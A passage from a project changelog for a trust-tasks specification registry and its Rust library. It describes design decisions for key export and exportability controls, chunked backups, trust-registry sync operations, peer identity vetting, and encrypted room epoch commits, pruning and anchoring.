  specifies the `chunkedTrustTask` algorithm the 1.0 prose anticipated.

  - `vta/backup/get-chunk/1.0` (client-pulled, non-consuming) and
    `vta/backup/put-chunk/1.0` (idempotent per index, checked against a
    pre-committed manifest).
  - `initiate-export/1.1` and `initiate-import/1.1`: the descriptor is a
    `oneOf` of the unchanged stream shape and a chunked shape carrying a
    manifest (chunkSize, chunkCount, per-chunk DigestMultibase) instead of
    an address and a bearer token. Released as a MINOR under SPEC §5.2's
    draft rule; a recipient must not return a chunked descriptor unless it
    was asked for one, so a stream exchange is wire-identical to 1.0.
  - `finalize-import/1.1`: completeness and whole-bundle integrity are
    checked before the password is used; adds `incompleteUpload` (with the
    missing indices, for resume) and `bundleDigestMismatch`.
  - `specs/vta/_shared/0.1/backup-transfer.schema.json` holds the shapes
    the four tasks share.

  The chunk-size ceiling is normative at 262144 bytes: the largest power
  of two whose chunk document survives base64url, DIDComm authcrypt and
  two nested forward wrappers under a 1 MiB mediator message limit.
  chunkCount is capped at 4096 so the manifest fits in one message too.



## [0.21.0](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.20.7...trust-tasks-rs-v0.21.0) — 2026-09-16


## [0.20.7](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.20.6...trust-tasks-rs-v0.20.7) — 2026-09-15


### Added

- **keys**: ML-DSA key types and signature algorithms ([#463](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/463))

`keyType` gains `mldsa44` and `mldsa65`; `SignAlgorithm` gains `ML-DSA-44` and
  `ML-DSA-65`. Both are edits in place on the existing `keys/_shared/0.1`
  components — adding a permitted enumeration value to a non-discriminating field
  is backwards-compatible under SPEC.md §5.2, so it relaxes a constraint rather
  than narrowing one and mints no new component or specification version.

  ## Why two ML-DSA parameter sets

  They are not redundant and should not be harmonised. W3C Quantum-Resistant
  Cryptosuites v1.0 defines Data Integrity suites only for ML-DSA-44
  (`mldsa44-jcs-2024`, `mldsa44-rdfc-2024`), while Trust Spanning Protocol Rev 3
  §8.1 mandates ML-DSA-65. The parameter set is chosen by whatever consumes the
  key, never by the holder, so a custodian serving both has to hold both. The
  descriptions say so, because the natural instinct on seeing two adjacent
  parameter sets is to delete one.

  ## Casing, which differs between the two enumerations on purpose

  `keyType` values are specification-defined and stay lowercase beside `ed25519`
  and `p256`. `SignAlgorithm` values are JOSE algorithm identifiers — externally
  owned, carried verbatim, never re-cased (§4.10 rule 5) — so they are the exact
  strings RFC 9964 registers in the JOSE Web Signature and Encryption Algorithms
  registry, hyphens and all. The descriptions explain the mismatch so it does not
  read as a normalization defect and get "fixed".

  ## Growth

  The set is expected to grow, and the generated libraries already anticipate it:
  `trust-tasks-codegen` marks every generated enum `#[non_exhaustive]` precisely
  "so that a value added to a schema's `enum` is not a break either", following
  the `StandardCode` precedent from 0.7.0. So a Rust consumer absorbs these two
  and the next ones without a compile error.

  The TypeScript side is a string-literal union, which widens rather than breaks
  for a consumer reading a value — but a consumer with an exhaustive `switch` and
  a `never` check will need a new arm. That is the same trade every enum addition
  in this registry has made, and it follows the precedent of #344, which added
  four `Capability` values as a `feat` without `!`. Flagging it so a reviewer can
  disagree rather than discover it.

  Both descriptions also carry the consumer rule the framework already applies to
  hash agility: a consumer that does not implement a value it receives MUST refuse
  the document rather than substitute one it does support.

  Bindings regenerated (`trust-tasks-codegen`, `build-ts-bindings`); 44 Rust test
  suites green under `--no-fail-fast`; `cargo fmt --all --check` clean. No version
  or changelog edited.



## [0.20.6](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.20.5...trust-tasks-rs-v0.20.6) — 2026-09-15


### Added

- **vtc/registry**: An operator surface for the trust-registry reconciler ([#460](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/460))

A Verifiable Trust Community publishes its membership to a trust registry
  through a queue, because the registry is a separate party that can be
  unreachable, unauthorised, or running an incompatible version at the moment a
  member joins. Today there is no specified way to look at that queue, and no
  specified way to act on it — so a membership change that never landed is
  invisible, and stays invisible until someone reads a log.

  Four tasks, one family:

  - `vtc/registry/sync-jobs/list/0.1` — enumerate the queue: which member, which
    mutation, how many attempts, and the registry's own last answer verbatim.
    `attempts` discriminates the two unrelated failures that look identical from
    outside: a registry that answered and refused, versus one that never answered.
  - `vtc/registry/sync-jobs/retry/0.1` — requeue an abandoned job. The only thing
    that re-drives one: the audit position that produced it has long since moved
    past. Bulk retry is spelled `allFailed: true` rather than an absent `jobId`,
    so a client that drops the identifier cannot silently become a bulk operation.
  - `vtc/registry/sync-jobs/discard/0.1` — delete one without dispatching it.
    Destructive, single-target by construction: a bulk form would let one request
    erase every record of a systemic failure.
  - `vtc/registry/records/list/0.1` — enumerate the recognition graph itself,
    from the registry (`source: "registry"`) or from what the community believes
    it published (`source: "local"`). The two are different questions and the
    answer worth having is the difference, so a consumer must not serve the
    registry view from a local cache — a stale local answer presented as the
    registry's is the exact fault an operator is looking for.

  Recognition has been specified only as a per-DID probe, which is the right
  shape for a decision and the wrong one for an operator: it cannot show that a
  member is missing from the registry, because you have to already suspect the
  member to ask.

  Both list tasks state that a nullable response member may be sent as `null` or
  omitted and that a producer must treat the two identically. That is not
  pedantry — the generated Rust bindings skip `None`, so an implementation built
  on them omits where the prose would say null, and a consumer that distinguished
  them would break against a conforming producer.

  Bindings regenerated; 896 trust-tasks-rs tests pass.



## [0.20.5](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.20.4...trust-tasks-rs-v0.20.5) — 2026-09-14


### Added

- **vta/webvh/dids/realign-keys**: A DID's key records follow the methods it publishes ([#456](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/456))

A key record's identifier *is* a verification-method identifier: it is what a
  mediator matches an inbound JWE recipient against, and what a caller reading a
  DID document would naturally hand to a signing task. An agent that names a
  record when it mints a key — rather than reading the document it has just
  published — names it correctly only for documents shaped the way it assumed.
  A document supplied by a caller or rendered from a template is free to identify
  its methods any way it likes, and then the agent holds a key the document
  addresses under a name the agent does not answer to.

  `keys/rename` cannot repair that, and should not be able to: its identifier gate
  exists so that a rename is not a way to write verification-method-shaped or
  namespace-colliding names into a key store. So the repair has to be a task whose
  **request carries no names at all** — the producer identifies a DID, and every
  identifier in the outcome is derived by the recipient from that DID's own
  published document. That is the whole design, and it is why this is a Trust Task
  rather than a parameterised rename.

  Three things the conformance section pins that an implementer would otherwise
  get wrong:

  - **Match records to methods by key material, never by position or by a `#key-N`
    pattern.** A record is what it is because of the key it holds; its current name
    is the thing being repaired and so cannot be an input to deciding what it
    should be. This is also what lets the repair reach a record someone has already
    renamed away from its method identifier, which is otherwise unreachable.
  - **All or nothing.** The renames interleave — one record's destination is
    another's current name — and in the general case form a cycle, so an
    implementation that requires each destination to be free before moving
    anything refuses the very shape the task exists for. The response example
    shows that case rather than a tidy one.
  - **A method whose key the recipient does not hold is reported, not an error.**
    "Nothing to move" and "that key is not here" are different answers and only
    the first means the DID is now consistent.

  Sits in the `vta/webvh/dids/*` family beside `rotate-keys`, and squarely in the
  "genuinely VTA-side" row of the two-ends-of-one-wire question: a hosting server
  has no notion of the key custody this renames, so there is no `did-management/*`
  counterpart to reuse.

  Bindings regenerated for both libraries.



## [0.20.4](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.20.3...trust-tasks-rs-v0.20.4) — 2026-09-11


### Added

- **vtc/vetting/vetters**: Vetter profile, listing and grant resend; manifest branding; ticket URI ([#453](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/453))

Applicants need to find vetters without the community publishing its vetters
  by fiat. A grant still lists nobody; a vetter opts in.

  vtc/vetting/vetters/profile/0.1 — vetter -> community. Replaces the sender's
  whole profile: `listed` (required), `displayName?` (1-128), `languages` (0-16
  BCP 47 tags, 2-35), `location?` ({ country alpha-2 upper case, region?,
  city? }), `methods` (1-3 VettingMethod), `acceptsDocumentation` (0-16
  VettingDocumentation), `availability?` (1-500), `contactHint?` (1-300),
  `events` (0-32 of { name 1-200, startDate, endDate, location?, https url? }),
  `ext?`. Returns `{ listed, updatedAt }`. Refuses a sender without a live vetter
  grant, or not an active member, with `vtc/vetting/vetters/profile:notEligible`;
  an event ending before it starts or more than 31 days after it with
  `malformedRequest`. Idempotent replace; deleted when the grant is revoked or
  the member leaves. issuedAt REQUIRED, proof RECOMMENDED.

  vtc/vetting/vetters/list/0.1 — any identified applicant or member ->
  community, read-only. Filters `language` (tag or `-` prefix), `country`,
  `region`, `city`, `method`, `eventFrom`/`eventTo`/`eventName`, `limit`
  (1-100, default 50), `cursor` (<= 512), `ext`. Returns `vetters`
  (ListedVetter: vetterDid, displayName?, languages, location?, methods,
  acceptsDocumentation, availability?, contactHint?, events with endDate >= today
  UTC, grantValidUntil, updatedAt) and `nextCursor?`. Only active members with a
  live grant and `listed: true`. States why the family has no `show`: a lookup by
  DID would reveal unlisted vetters.

  vtc/vetting/vetters/resend/0.1 — vetter -> community. Empty payload; the
  community re-delivers the sender's live vetter role credential, unchanged, over
  credential-exchange/issue and returns `{ credentialId, validUntil }`.
  `vtc/vetting/vetters/resend:notGranted` when there is no live grant.

  The shared profile pieces live in vtc/_shared/0.1/vetter-profile.

  vtc/join-requests/manifest/0.2 — the response gains optional `branding`
  (CommunityBranding: displayName 1-128, accentColor #rrggbb, https logoUrl
  <= 2048, ext). Additive, outside every criterion, so no requirementsDigest
  covers it. Example added.

  vetting/request/0.1 — informative "Ticket URI" section for the QR payload:
  vetting-ticket:?v=1&community=..&vetter=..&ticket=..&secret=.. or ..&code=..

  vtc/vetting/vetters/grant/0.1 — links profile, list and resend; revoking a
  grant deletes the profile; the consent text now says a grant alone lists
  nobody. The identity-vetting ceremony relates vtc/vetting/vetters/list.

  Rust and TS bindings regenerated.

- **vtc/vetting/vetters**: Grant the vetter role, and pin the eligibility presentation ([#452](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/452))

Vetter eligibility is a community-issued role credential, and this adds the
  task that issues it.

  vtc/vetting/vetters/grant/0.1 — community administrator -> community, proof
  REQUIRED. `{ memberDid, validitySeconds? (86400..=63072000) }` returns
  `{ endorsementId, credentialId, validFrom, validUntil }`. The community issues
  the member an EndorsementCredential whose endorsement is
  `{ type: CommunityRole, role: vetter, communityDid }`, with a revocation
  credentialStatus entry and 365 days' validity by default, and delivers it
  over credential-exchange/issue. A member with a live grant gets that grant
  back. Revocation is vtc/endorsements/revoke; removing a member revokes their
  grants. Administrator capability only; `notMember` for a non-member.

  vetting/request/0.1 — `eligibilityVp` is now a documented, still-optional
  presentation: W3C v2 `@context` first, `VerifiablePresentation` type,
  `holder` the vetter, `nonce` the request document id, `domain` the
  applicant's joinDid, an `authentication` Data Integrity proof, and the
  community's CommunityRole credential for the manifest's
  eligibleVetters.role among its credentials. The applicant's check is
  advisory; the community is authoritative.

  vtc/join-requests/manifest/0.2 — `eligibleVetters.role` names the role in a
  community-issued CommunityRole endorsement credential.

- **vtc/vetting**: Withdraw a vetting statement, and the identity-vetting ceremony ([#451](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/451))

* feat(vetting): peer identity-vetting request, session and decline

  A community that admits people on peer identity vetting needs its members
  to check applicants before it decides: in person or on a call, against
  whatever documentation each vetter accepts, ending in a signed statement
  the applicant later submits. That exchange runs between two people's
  agents, with no community service party to it, so it gets its own
  top-level family.

  - vetting/request/0.1 — applicant -> vetter. Carries the community, the
    requirementsDigest being gathered for, the join DID (equal to the
    issuer), and a ticket or an introduction. The response accepts with a
    requestId and a presentation of the vetter's membership and role.
    Refusals are trust-task-error codes; a wrong short ticket code gets no
    reply at all, so guessing learns nothing.
  - vetting/session/0.1 — vetter -> applicant, opened while the two are
    together. Issues the challenge and required claims; the response is the
    signed Vetting Card. The session document's id is the statement's
    taskContext and its task digest binds it, mirroring witness/session. The
    spoken match code is derived from that id so both agents compute it.
  - vetting/decline/0.1 — vetter -> applicant, reason optional, never sent to
    the community.

- **vetting**: Peer identity-vetting request, session and decline ([#450](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/450))

* feat(vetting): peer identity-vetting request, session and decline

  A community that admits people on peer identity vetting needs its members
  to check applicants before it decides: in person or on a call, against
  whatever documentation each vetter accepts, ending in a signed statement
  the applicant later submits. That exchange runs between two people's
  agents, with no community service party to it, so it gets its own
  top-level family.

  - vetting/request/0.1 — applicant -> vetter. Carries the community, the
    requirementsDigest being gathered for, the join DID (equal to the
    issuer), and a ticket or an introduction. The response accepts with a
    requestId and a presentation of the vetter's membership and role.
    Refusals are trust-task-error codes; a wrong short ticket code gets no
    reply at all, so guessing learns nothing.
  - vetting/session/0.1 — vetter -> applicant, opened while the two are
    together. Issues the challenge and required claims; the response is the
    signed Vetting Card. The session document's id is the statement's
    taskContext and its task digest binds it, mirroring witness/session. The
    spoken match code is derived from that id so both agents compute it.
  - vetting/decline/0.1 — vetter -> applicant, reason optional, never sent to
    the community.



### Specifications

- **vtc/join-requests/manifest**: Advertise identity-vetting requirements per criterion ([#449](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/449))

* spec(vtc/join-requests/manifest): advertise identity-vetting requirements per criterion

  A community that admits people on peer identity vetting has to say what it
  needs before anyone applies: how many statements, from distinct eligible
  vetters, by which methods, with what independence. A presentation-definition
  can ask for "credentials of type EndorsementCredential"; it cannot count
  issuers, cap relationships, or require that an issuer holds a role.

  0.2 adds an optional `vetting` object beside each criterion's
  presentation-definition, and a `requirementsDigest` (JCS -> multihash ->
  multibase over the criterion) that names one version of it, so an applicant
  who started under older requirements can be evaluated under them within the
  community's `requirementsGrace`.

  Every number is community policy. The schema carries no defaults: an absent
  member means no constraint of that kind. `acceptedDocumentClasses` is
  optional and absent by default, because each vetter decides what
  documentation they accept.

  The shared vocabulary (method, document class, accepted documentation,
  declared relationship) lands in `vetting/_shared/0.1`, so the manifest and
  the vetting/* peer tasks that follow compare values rather than translate
  them. Claim types reuse persona's `ClaimType` rather than redefining it.

  0.1 is untouched.



## [0.20.3](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.20.2...trust-tasks-rs-v0.20.3) — 2026-09-10


### Specifications

- **keys**: Release one key's private half, by name ([#446](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/446))

A custodian holds private keys and uses them on request so the material never
  has to leave. Sometimes it does have to: an operator backing up one key, a
  service being handed the identity it will run as, a migration to another
  custodian.

  There was no specified way to ask. Implementations reached for whatever export
  happened to exist — in the reference implementation, a URI called
  `vta/seeds/export-mnemonic` that exports no mnemonic and no seed. It is a
  per-key secret export wearing the name of the thing it was migrated from, in the
  wrong family, gated on an authority far wider than the act needs, and with no
  published spec at all. Three operator commands sit on it.

  This is that operation, named honestly and in the family it belongs to.

  **One key per request, deliberately.** A batch form would make a hundred
  releases one decision, and the value of this shape is that each is its own —
  something the custodian can refuse, record and rate-limit individually. Two of
  the nine negative fixtures are the batch shapes someone would reach for first: a
  `keyId` array, and a `keyIds` member arriving alongside. A third is a
  `contextId` selector, because "every key in a context" is a different request
  with a different risk and must not be reachable by widening this one.

  **Entitlement is necessary and not sufficient**, and that is the substance of
  Authorization. Two refusals hold regardless of how authorised the caller is, so
  both are consumer requirements rather than policy:

  - `neverExportable` — material that exists only inside the custodian and is
    reproducible nowhere. A custodian making an exception for a sufficiently
    privileged caller would be describing a different key than the one it stored.
  - `notExportable` — a key marked not releasable via `keys/set-exportability`. A
    refusal about the key, not the asker: no amount of authority satisfies it, only
    having the restriction lifted first, which is deliberately harder than imposing
    it was.

  Kept as two codes rather than one because they send an operator to different
  places — the first is a property that cannot change, the second a decision that
  can — and only one of them is worth trying to do something about.

  A refusal is a `trust-task-error`, never a response document with an empty
  `privateKeyMultibase`. A producer reading that shape cannot tell a withheld key
  from a released one, and an empty string where a key belongs is the value most
  likely to be installed and used.

  Another fixture is a `deliverTo` member: the response goes to the producer that
  asked, established by the envelope. A destination on the request would be an
  open redirect for key material.



## [0.20.2](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.20.1...trust-tasks-rs-v0.20.2) — 2026-09-10


### Specifications

- **keys**: A key can be marked as never leaving its custodian ([#443](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/443))

A custodian holds private keys and will release some of them to an entitled
  caller — that is what `vta/contexts/secrets` exists for. For some keys that is
  exactly wrong: the key signs something whose authority should never be
  reproducible outside the custodian, and no future caller, however well
  authorised, should be able to walk away with it.

  Two parts.

  **`exportable` on the shared `KeyRecord`.** `false` means the custodian refuses
  every export of the key and serves only *uses* of it — signing, key agreement —
  so the material never leaves.

  Absence means the key may be exported. That is the permissive reading and it is
  deliberate: it is what every record written before this member existed already
  meant, so a custodian adding the member cannot silently retract access its
  callers already have. Stated in prose, and **no JSON Schema `default` is
  declared** — a declared default is materialised by the bindings, the field
  becomes non-optional, and an absent member would reappear as an explicit `true`
  on re-serialisation, breaking round-trip idempotence for every existing record.
  The generated field is `Option<bool>`, which is the check that this was done
  right. There is a `$comment` in the schema saying so, because the mistake is
  easy to make twice.

  The member also does not speak to recoverability: a custodian's whole-store
  backup is a different mechanism from an export to a caller. If it did, operators
  would avoid the flag for fear of stranding a key, which would be the opposite of
  the intended effect.

  **`keys/set-exportability/0.1`** changes it. The substance is in Authorization,
  and it is one rule:

  > A consumer **MUST** require strictly stronger authorization to set
  > `exportable: true` on a key that currently carries `false` than it requires to
  > set `false` in the first place.

  That asymmetry is the whole value of the member. A restriction the party who
  imposed it can lift unilaterally protects against accident but not against a
  compromised caller holding that party's credentials — which is the case the
  restriction exists for. Because the directions are checked differently, reaching
  the authority that can impose it does not reach the authority that can remove it.

  What "strictly stronger" is made of is left to the consumer — a second approver,
  an operator with authority the ordinary administrator lacks, a
  re-authentication are all reasonable — because §7.3 item 13 forbids a
  specification from declaring that consent, approval or a step-up is required.
  What this spec constrains is the *relation* between the two entitlements, not
  the mechanism behind either.

  `exportable` is an absolute state, not a toggle, so a producer that retries a
  request whose reply was lost lands where it asked rather than the opposite; the
  task is idempotent and "already in this state" is explicitly not a conflict.
  One of the nine negative fixtures is a `toggle` member, and another is
  `"exportable": "false"` — truthy in several languages, and the most dangerous
  possible misreading of this task.

  Response wraps the record in `key` to match `keys/show` and `keys/create`;
  `keys:notFound` is the family code from the category conventions, and
  `permissionDenied` stays the standard one, named in prose as §3 of those
  conventions requires.



## [0.20.1](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.20.0...trust-tasks-rs-v0.20.1) — 2026-09-10


### Specifications

- **vta/contexts/secrets**: A service fetches the keys of the DID it operates ([#440](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/440))

A service the VTA holds an identity for — a mediator, a data-room host, any
  long-running integration — has to hold that DID's private keys to decrypt what
  is addressed to it. It cannot ask per frame, so it fetches them at startup.

  There was no specified way to do that. The one path that worked was
  `vta/seeds/export-mnemonic`, which is unspecced, exports no mnemonic (it is a
  per-key secret export that kept the name of what it was migrated from), and is
  gated on global Admin — so being a service required authority over the whole
  agent, and assembling a bundle meant one call per key.

  This is one request naming one context, one response carrying that context's
  DID and its key material, and one authorization decision about the one thing
  being decided: may this caller act in this context.

  Three things the prose is deliberate about:

  - **The entitlement is scope, not rank.** A service authorised for its own
    context reaches exactly the DID it was provisioned with, and a party with wide
    authority over the recipient is not thereby entitled to any context's keys. A
    consumer implementing this as a privilege level gets it backwards and hands a
    broadly-authorised caller everything, so Authorization says so outright.

  - **Entitlement is checked before existence**, which is what makes `notFound`
    safe to return at all: it is only ever said to a caller already entitled to
    that id, so the pair leaks nothing about ids the caller may not reach.

  - **`secrets` MAY be empty**, and that is a provisioning state rather than a
    failure. A consumer that reports it as an error misreports a context that is
    merely not provisioned yet.

  `proofRequirement.request` is REQUIRED rather than the usual RECOMMENDED: an
  unsigned ask must not be sufficient on a task whose answer is a private key.
  The response is evidentiary in the other direction — it is the recipient's own
  record of what it released, to whom, and when, which is the only durable account
  of a secret leaving.



## [0.20.0](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.19.4...trust-tasks-rs-v0.20.0) — 2026-09-10


### Specifications

- **process-attestation**: Add a provenance category, tighten the digest floor, drop the duplicated byteLength ([#437](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/437))

Three review findings from #430 that were left open at merge, resolved
  together because two of them touch the same schema.

  Category. process-attestation and trust-ceremony-receipt both shipped as
  category "framework", which the meta-schema documents as
  "framework-defined meta-tasks (trust-task-error, trust-task-discovery,
  etc.)". Neither is one: framework otherwise holds only reserved
  trust-task-* slugs. Neither is reputation either, which scores a party
  rather than an artifact's history. Adds "provenance" - evidence of how
  an artifact or a flow came to be - and points both specs at it, so
  framework again holds only what its own gloss describes. Per CLAUDE.md
  this is the two-file lockstep change: the enum in spec.meta.schema.json
  and the TT_CATEGORIES entry in website/assets/data.js, which is source
  and is not regenerated by the build.

  Digest floor. The pattern admitted 16 base64url characters, about 96
  bits, below every algorithm in the enum - sha-256 is 43 characters and
  sha-512 is 86. A truncated or algorithm-mismatched digest therefore
  reached a Verifier as a well-formed artifact identifier. The floor is
  now 43. Every digest in the examples and fixtures is already 43, so
  nothing in the registry moves.

  Duplicated byteLength. disclosed.document.byteLength restated
  artifact.byteLength with nothing requiring the two to agree - the exact
  trap the spec calls out a few paragraphs earlier when it declines to
  make the determination a disclosure category. Removed, rather than
  legislated against, so the disagreement is unrepresentable: document now
  carries only what artifact does not. The worked example and the
  disclosure prose are updated to match.

  Breaking. Removing the member drops a field from the generated Disclosed
  type in both libraries, and the digest floor rejects documents that
  previously validated. In place in 0.1 per SPEC 5.2 - both specs are
  draft, so schema and prose may change without notice.



## [0.19.4](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.19.3...trust-tasks-rs-v0.19.4) — 2026-09-10


### Added

- **process-attestation**: Add Process Attestation Trust Task 0.1 ([#430](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/430))

* feat(process-attestation): add Process Attestation Trust Task 0.1

- **rooms/epoch/commits**: A host relays commits, so a renewal is not O(n) deliveries ([#432](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/432))

Every epoch change is a commit and every member must apply it or fall out of the
  group. Without somewhere to fetch one from, the only way it reaches a member is
  the owner sending it — O(n) deliveries per renewal, to parties the owner must
  have addresses for, all of which have to be online or have inboxes. A room whose
  members are people with browsers does not have that.

  `rooms/epoch/mint` gains an optional `commit`, published where it is produced:
  minting is the moment the committer holds it, and a separate publish task would
  be a second chance to forget. A room that advances without leaving the commit
  somewhere fetchable **forks** — every member who missed the delivery is left at
  an epoch the room has moved past.

  **A host may relay a commit although it may not relay a Welcome**, and the note
  says so rather than leaving it to be re-derived. A Welcome names the party
  joining, which on `private` is the thing the tier withholds. A commit is
  ciphertext plus a leaf index and names nobody: a host relaying them learns that
  the room moved, which it knew from `epoch`, and that some member is behind, which
  fetching anything already tells it. So it authorises exactly as a record read
  does — a `read` chain, and no host session on `private`.

  Two rules that exist because MLS is strict and the failures are silent:

  - **Ordered, with no gaps.** Commits apply in sequence; one applied out of order
    or over a gap is rejected by the group. A host missing one MUST return the run
    it holds UP TO the gap and stop. A short answer is recoverable; a set with a
    hole in it is a member stuck at an epoch with no explanation.
  - **`roomEpoch` is not `sinceEpoch` plus the count**, and a consumer MUST NOT
    compute it that way. They differ exactly when a commit is missing or a page
    ended early, and that difference is the useful part: a member who applies
    everything served and is still behind knows a delivery is missing rather than
    concluding their own state is broken.

  What it does not do, stated: it does not make a commit REACH an offline member,
  only make one fetchable — a member who never comes back never catches up, and a
  room that removes them is doing the right thing. And it is not a substitute for
  the epoch key chain: a commit moves a member forward, a rung lets them read
  backwards, and a member who applies every commit and fetches no rungs can write
  to the room and read nothing written before they arrived.

  422 specifications against 422 TypeScript and 417 Rust modules, all agreeing.

- **rooms/epoch/prune**: A room decides to stop being able to read its own past ([#431](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/431))

The verb behind `rooms/create`'s `retentionPolicy`. A room that chose `chained`
  keeps its whole history readable; this is how such a room decides, later and
  deliberately, that some of it should stop being.

  **What is destroyed is the rungs, not the records**, and describing it as
  deleting records would describe something else. A pruned room still holds every
  record and a host still serves them. What is gone is the ability to *derive* the
  keys they were sealed under.

  That cuts both ways and both are easy to get wrong on screen. A member who
  already walked the chain keeps what they derived — a key someone has read is a
  key they have, and nothing here reaches into an agent. A member who joins
  afterwards can never read that span however much authority they are granted: the
  host serves them ciphertext and no key exists to open it. Closer to losing a key
  than to shredding a document.

  `admin`, not `curate` and not `write`. Pruning makes no statement about any
  record, so `curate` is the wrong shape as well as the wrong strength — and every
  member who can write can curate, which would put "end the room's readable
  history" within reach of every writer. It belongs beside `rooms/epoch/mint`,
  being the same class of act.

  `beforeEpoch` at or above the room's current epoch is REFUSED rather than
  performed. `beforeEpoch: currentEpoch` reads like "keep from here" and would drop
  every rung, leaving a member who restarts unable to derive anything below the
  epoch they are handed next — a plausible typo with a consequence nobody would
  choose.

  `earliestRung` reports **reach, not the request**, and a host MUST NOT echo
  `beforeEpoch` into it. A chain can already have a gap, and a prune below one
  changes nothing about how far back a member can actually walk; echoing the
  request would tell an operator they had achieved something they had not.
  `pruned: 0` is a success for the same reason.

  No soft delete, stated as a MUST: a host that kept the rungs would defeat the
  operation while reporting success, and a rung retained "just in case" is a rung
  that can be produced under compulsion — which is the state the owner was trying
  to leave.

  422 specifications against 422 TypeScript and 417 Rust modules, all agreeing.

- **rooms/owner/anchor**: A room writes its own state where a host cannot ([#429](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/429))

Everything else in this family produces values a host asserts. An anchor is the
  one statement a host does not make, cannot forge, and cannot show two members two
  versions of — because witnesses co-sign the `did:webvh` log entry it rides, so it
  is singular. An anchor that did not ride one would be a value the host could
  equally have made up.

  Three attacks die together and none dies without it: a rolled-back room, whose
  every value is its own; a forked group, which the MLS epoch authenticator catches
  because every member derives it independently and no host can compute it; and
  equivocation about contents, where an anchored root is the copy the host did not
  choose — for **every member at once**, needing neither a gossip channel rooms
  deliberately lack nor durable state in a member's agent.

  **The owner holds one of the three values it publishes**, and getting that wrong
  is what an earlier design note did. `rooms/epoch/mint` answers `{roomId, epoch}` —
  no watermark, and no reason there should be one: minting acts on the epoch, while
  the watermark and the commitment are facts about the room's records, which live at
  the host. So an anchor is assembled from a read, and all three head values MUST
  come from ONE response: a root and a version from two reads can straddle a write,
  and the pair is then individually correct and jointly false.

  That the owner anchors a value the host gave it looks circular and is not. The
  owner does not vouch for the root — it did not compute the tree. The anchor makes
  the root singular and witnessed, which is Certificate Transparency's arrangement
  exactly: the operator's own tree head is what gets published, and gossip is what
  makes equivocation fatal.

  A recipient SHOULD reconcile first and MUST report the outcome, and **MUST NOT
  refuse to anchor on a failed reconciliation.** An owner withholding an anchor
  from a suspect room leaves it with no witnessed statement at all, which is the
  position a misbehaving host benefits from.

  `notWitnessed` is a refusal rather than a warning: an entry nobody co-signed
  looks like an anchor and carries none of the property, which is worse than its
  absence because a member checking it would believe they had checked something.

  The cost is stated where an operator will read it. `vta/webvh/dids/update/1.0`
  needs nothing added, but supplying a document ROTATES the DID's update key and
  refreshes its pre-rotation commitments — so cadence is an operational decision
  rather than only a freshness one.

  Two members ride along, because an anchor nobody reads is a log entry:

  - **`ReadVerification.anchor`** on `rooms/keys/{read,browse}`. The only one of
    those checks a FIRST-TIME reader can make — no history, no peer, no gossip —
    and the only place a **rollback** is visible: a host serving a state older than
    the room's own published statement is `behind`, and nothing else in this family
    catches that. `notChecked` is deliberately not a synonym for `none`: one says
    the room published nothing, the other says nobody looked.
  - **`anchorCadence`** on `rooms/create`, which makes silence legible. A room that
    says `renewal` and has not anchored in ten epochs is telling a member
    something, and a member who did not know what to expect could not have noticed.
    Deliberately not a duration: a room promising "daily" would make a claim its
    owner's availability cannot keep, and a member comparing against a clock would
    read an owner's holiday as a host's misbehaviour.

  Scaffolded with `npm run new-spec`. 422 specifications against 422 TypeScript and
  417 Rust modules, all agreeing; `cargo test --workspace` green.



## [0.19.3](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.19.2...trust-tasks-rs-v0.19.3) — 2026-09-09


### Added

- **rooms/keys**: Read and browse — a member's agent fetches, checks, and opens ([#426](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/426))

The last unbuilt piece of the rooms surface, and the missing half of verified
  reads. Both were the same piece, as `data-rooms-read-through.md` works out: the
  console cannot address a host (its carrier drops the recipient, deliberately),
  and a `dataCommitment` is inert without a party that keeps the last root. The
  member's own agent is the answer to both.

  `rooms/keys/read` is four acts that today belong to three parties — mint the
  presentation, ask the host, check what came back, open it. The fourth decides
  where the other three go: the epoch key never leaves the key holder, so a member
  doing the middle two themselves holds a half-verified record in between and
  still makes two more round trips.

  What the recipient checks, and each is stated because each has a way of being
  skipped:

  1. the reply is signed by the host that was ADDRESSED — the proof verifies and
     the proven signer binds to the `host` named, or it is a reply from somebody
     else;
  2. the trace reaches the commitment served BESIDE IT, with the leaf preimage
     reassembled from the response itself — never a root kept from an earlier read;
  3. the root against what the agent has seen at this `headVersion`, which is the
     comparison no other party on the member's side can make.

  **A verdict is never an error**, and `ReadVerification` says so in the shared
  schema rather than in two places. A member's own agent refusing a record because
  the HOST misbehaved punishes the member for somebody else's act, and locks them
  out of the room holding the records that would show what happened. The
  consequence belongs on the write path. `priorRoots` is REQUIRED so an agent that
  keeps no history has to answer `notChecked` rather than omit the question —
  which is not a synonym for `noneHeld`: one says nothing was found, the other
  says nothing was looked for.

  `rooms/keys/browse` carries the check that only a listing can do. A reader
